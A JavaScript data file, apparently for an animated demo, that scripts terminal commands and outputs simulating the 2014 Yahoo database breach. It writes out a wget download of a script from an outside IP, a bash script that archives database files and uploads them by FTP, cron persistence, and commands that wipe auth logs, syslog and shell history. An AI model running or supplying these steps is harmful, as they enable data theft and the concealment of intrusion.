// Terminal commands for backdoor attack simulation
// Each command simulates realistic hacking activity

export const terminalCommands = [
    // Phase 1: Reconnaissance
    {
        phase: "reconnaissance",
        command: "ssh admin@yahoo-db-primary.internal",
        output: `Connecting to yahoo-db-primary.internal...
The authenticity of host 'yahoo-db-primary.internal' can't be established.
RSA key fingerprint is SHA256:nThbg6kXUpJWGl7E1IGOCspRomTxdCARLviKw6E5SY8.
Are you sure you want to continue connecting (yes/no)? yes
Warning: Permanently added 'yahoo-db-primary.internal' (RSA) to the list of known hosts.
admin@yahoo-db-primary.internal's password: ********
Last login: Wed Dec 10 14:23:45 2014 from 10.0.0.1
Welcome to Yahoo! Database Server (Ubuntu 14.04.1 LTS)

 * Documentation:  https://help.yahoo.com/`,
        type: "success",
        delay: 2000
    },
    {
        phase: "reconnaissance",
        command: "whoami",
        output: "admin",
        type: "output",
        delay: 300
    },
    {
        phase: "reconnaissance",
        command: "uname -a",
        output: "Linux yahoo-db-primary 3.13.0-39-generic #66-Ubuntu SMP x86_64 GNU/Linux",
        type: "output",
        delay: 400
    },
    {
        phase: "reconnaissance",
        command: "cat /etc/passwd | grep -v nologin",
        output: `root:x:0:0:root:/root:/bin/bash
admin:x:1000:1000:Yahoo Admin:/home/admin:/bin/bash
mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
yahoo_backup:x:1001:1001::/var/yahoo/backup:/bin/bash`,
        type: "output",
        delay: 500
    },
    {
        phase: "reconnaissance",
        command: "sudo -l",
        output: `Matching Defaults entries for admin on yahoo-db-primary:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User admin may run the following commands on yahoo-db-primary:
    (ALL : ALL) ALL`,
        type: "warning",
        delay: 600
    },

    // Phase 2: Exploitation
    {
        phase: "exploitation",
        command: "cd /var/yahoo/database && ls -la",
        output: `total 2936012800
drwxr-xr-x  5 mysql mysql       4096 Dec 10 08:00 .
drwxr-xr-x 12 root  root        4096 Dec  9 22:00 ..
-rw-r-----  1 mysql mysql 1288490189824 Dec 10 07:55 users_full.sql
-rw-r-----  1 mysql mysql  919249592320 Dec 10 07:55 passwords_encrypted.sql
-rw-r-----  1 mysql mysql  796917760000 Dec 10 07:55 security_questions.sql
-rw-r-----  1 mysql mysql      24576000 Dec 10 07:55 admin_accounts.sql
-rw-r-----  1 mysql mysql       1048576 Dec 10 07:55 api_keys.sql
drwxr-x---  2 mysql mysql       4096 Dec  5 14:30 backups/
drwxr-x---  2 mysql mysql       4096 Dec  1 09:00 logs/`,
        type: "success",
        delay: 800
    },
    {
        phase: "exploitation",
        command: "head -20 users_full.sql",
        output: `-- Yahoo User Database Full Export
-- Generated: 2014-12-10 07:55:00 UTC
-- Total Records: 3,000,000,000

SET NAMES utf8mb4;
SET FOREIGN_KEY_CHECKS = 0;

DROP TABLE IF EXISTS \`users\`;
CREATE TABLE \`users\` (
  \`id\` bigint(20) NOT NULL AUTO_INCREMENT,
  \`email\` varchar(255) NOT NULL,
  \`password_hash\` char(32) NOT NULL,
  \`full_name\` varchar(255) DEFAULT NULL,
  \`phone\` varchar(50) DEFAULT NULL,
  \`dob\` date DEFAULT NULL,
  \`security_question\` varchar(255) DEFAULT NULL,
  \`security_answer_hash\` char(32) DEFAULT NULL,
  \`created_at\` datetime NOT NULL,
  \`last_login\` datetime DEFAULT NULL,`,
        type: "output",
        delay: 700
    },
    {
        phase: "exploitation",
        command: "mysql -u yahoo_admin -p -e \"SELECT COUNT(*) FROM users;\"",
        output: `Enter password: ********
+----------------+
| COUNT(*)       |
+----------------+
| 3000000000     |
+----------------+`,
        type: "success",
        delay: 1000
    },
    {
        phase: "exploitation",
        command: "mysql -u yahoo_admin -p -e \"SELECT id, email, password_hash FROM users LIMIT 5;\"",
        output: `Enter password: ********
+----+---------------------------+----------------------------------+
| id | email                     | password_hash                    |
+----+---------------------------+----------------------------------+
|  1 | admin@yahoo-inc.com       | 5f4dcc3b5aa765d61d8327deb882cf99 |
|  2 | michael.adams@yahoo.com   | e99a18c428cb38d5f260853678922e03 |
|  3 | sarah.chen@yahoo.com      | d8578edf8458ce06fbc5bb76a58c5ca4 |
|  4 | james.wilson@yahoo.com    | 25d55ad283aa400af464c76d713c07ad |
|  5 | emily.brown@yahoo.com     | 5d41402abc4b2a76b9719d911017c592 |
+----+---------------------------+----------------------------------+`,
        type: "success",
        delay: 1200
    },

    // Phase 3: Backdoor Installation
    {
        phase: "persistence",
        command: "wget http://185.123.45.67/backdoor.sh -O /tmp/backdoor.sh",
        output: `--2014-12-10 14:25:33--  http://185.123.45.67/backdoor.sh
Connecting to 185.123.45.67:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 2048 (2.0K) [application/x-sh]
Saving to: '/tmp/backdoor.sh'

/tmp/backdoor.sh     100%[===================>]   2.00K  --.-KB/s   in 0s

2014-12-10 14:25:33 (156 MB/s) - '/tmp/backdoor.sh' saved [2048/2048]`,
        type: "warning",
        delay: 1500
    },
    {
        phase: "persistence",
        command: "cat /tmp/backdoor.sh",
        output: `#!/bin/bash
# Yahoo Data Exfiltration Script
# WARNING: This is a SIMULATION for educational purposes

FTP_SERVER="185.123.45.67"
FTP_USER="data_collector"
FTP_PASS="[REDACTED]"
DATA_DIR="/var/yahoo/database"

# Create compressed archive
echo "[*] Compressing database files..."
tar -czf /tmp/yahoo_data.tar.gz $DATA_DIR/*.sql

# Upload via FTP
echo "[*] Starting data transfer..."
ftp -n $FTP_SERVER <<EOF
user $FTP_USER $FTP_PASS
binary
put /tmp/yahoo_data.tar.gz
bye
EOF

# Clean up
echo "[*] Cleaning traces..."
rm -f /tmp/yahoo_data.tar.gz

echo "[+] Exfiltration complete!"`,
        type: "error",
        delay: 800
    },
    {
        phase: "persistence",
        command: "chmod +x /tmp/backdoor.sh",
        output: "",
        type: "output",
        delay: 300
    },
    {
        phase: "persistence",
        command: "sudo /tmp/backdoor.sh",
        output: `[sudo] password for admin: ********
[*] Compressing database files...
[*] Starting data transfer...`,
        type: "warning",
        delay: 1000
    },

    // Phase 4: Data Exfiltration
    {
        phase: "exfiltration",
        command: "",
        output: `Connected to 185.123.45.67.
220 (vsFTPd 3.0.2)
331 Please specify the password.
230 Login successful.
200 Switching to Binary mode.
local: /tmp/yahoo_data.tar.gz remote: yahoo_data.tar.gz
200 PORT command successful.`,
        type: "output",
        delay: 500
    },
    {
        phase: "exfiltration",
        command: "",
        output: `150 Ok to send data.
Transferring: users_full.sql (1.2 TB)... 
[████████████████████░░░░░░░░░░░░░░░░░░░░] 52% | 624 GB | ETA: 24 min`,
        type: "warning",
        delay: 2000
    },
    {
        phase: "exfiltration",
        command: "",
        output: `[████████████████████████████████████████] 100% | 1.2 TB | Complete
Transferring: passwords_encrypted.sql (856 GB)...
[████████████████████████████████████████] 100% | 856 GB | Complete
Transferring: security_questions.sql (742 GB)...
[████████████████████████████████████████] 100% | 742 GB | Complete`,
        type: "success",
        delay: 3000
    },
    {
        phase: "exfiltration",
        command: "",
        output: `226 Transfer complete.
2936012800000 bytes sent in 172800 secs (17.0 MB/s)
221 Goodbye.
[*] Cleaning traces...
[+] Exfiltration complete!

=== ATTACK SUMMARY ===
Total Data: 2.8 TB
Records: 3,000,000,000
Duration: 48 hours
Status: SUCCESS`,
        type: "success",
        delay: 1500
    },

    // Phase 5: Persistence & Cleanup
    {
        phase: "cleanup",
        command: "(crontab -l 2>/dev/null; echo \"0 3 * * * /tmp/backdoor.sh\") | crontab -",
        output: "",
        type: "warning",
        delay: 500
    },
    {
        phase: "cleanup",
        command: "crontab -l",
        output: `# Crontab for admin
0 3 * * * /tmp/backdoor.sh`,
        type: "output",
        delay: 400
    },
    {
        phase: "cleanup",
        command: "echo \"\" > /var/log/auth.log",
        output: "",
        type: "output",
        delay: 300
    },
    {
        phase: "cleanup",
        command: "echo \"\" > /var/log/syslog",
        output: "",
        type: "output",
        delay: 300
    },
    {
        phase: "cleanup",
        command: "history -c && rm -f ~/.bash_history",
        output: "",
        type: "output",
        delay: 300
    },
    {
        phase: "cleanup",
        command: "exit",
        output: `logout
Connection to yahoo-db-primary.internal closed.

╔════════════════════════════════════════════════════════════╗
║          🔓 ATTACK SIMULATION COMPLETE 🔓                  ║
╠════════════════════════════════════════════════════════════╣
║  Data Exfiltrated: 3,000,000,000 user records              ║
║  Total Size: 2.8 TB                                        ║
║  Attack Duration: ~48 hours                                ║
║  Discovery: 2 years later (September 2016)                 ║
╚════════════════════════════════════════════════════════════╝`,
        type: "success",
        delay: 1000
    }
];

export default terminalCommands;
